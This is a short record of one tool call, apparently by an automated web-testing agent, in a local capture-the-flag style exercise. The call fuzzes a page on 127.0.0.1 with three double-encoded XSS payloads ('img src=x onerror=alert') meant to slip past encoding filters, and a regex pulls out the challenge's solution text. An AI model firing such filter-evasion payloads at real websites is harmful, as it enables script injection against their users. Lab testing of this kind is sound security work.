# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":3,"query":{"name":"{{params(payload)}}"},"regexp-match":"solution-text'\u003e([^\u003c]{0,100})|solution-text\"\u003e([^\u003c]{0,100})","url":"http://127.0.0.1:32816/page","variables":{"payload":["\u0026amp;lt;img src=x onerror=alert('XSS')\u0026amp;gt;","\u0026#38;lt;img src=x onerror=alert('XSS')\u0026#38;gt;","%26lt;img src=x onerror=alert('XSS')%26gt;"]}},"identifier":"double_decode_test"}
```

